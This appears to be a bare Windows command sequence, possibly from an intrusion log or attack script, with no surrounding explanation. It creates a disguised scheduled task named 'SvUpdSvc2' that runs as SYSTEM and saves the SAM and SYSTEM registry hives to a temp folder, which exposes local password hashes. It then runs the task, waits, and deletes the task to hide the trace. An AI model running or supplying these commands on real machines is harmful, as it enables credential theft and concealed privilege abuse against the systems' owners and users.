schtasks /create /tn SvUpdSvc2 /tr "C:\Windows\System32\cmd.exe /c reg save HKLM\SAM C:\Windows\Temp\sam3.hiv & reg save HKLM\SYSTEM C:\Windows\Temp\system3.hiv" /sc once /st 23:59 /ru SYSTEM /f
schtasks /run /tn SvUpdSvc2
ping -n 8 127.0.0.1 >nul
schtasks /delete /tn SvUpdSvc2 /f
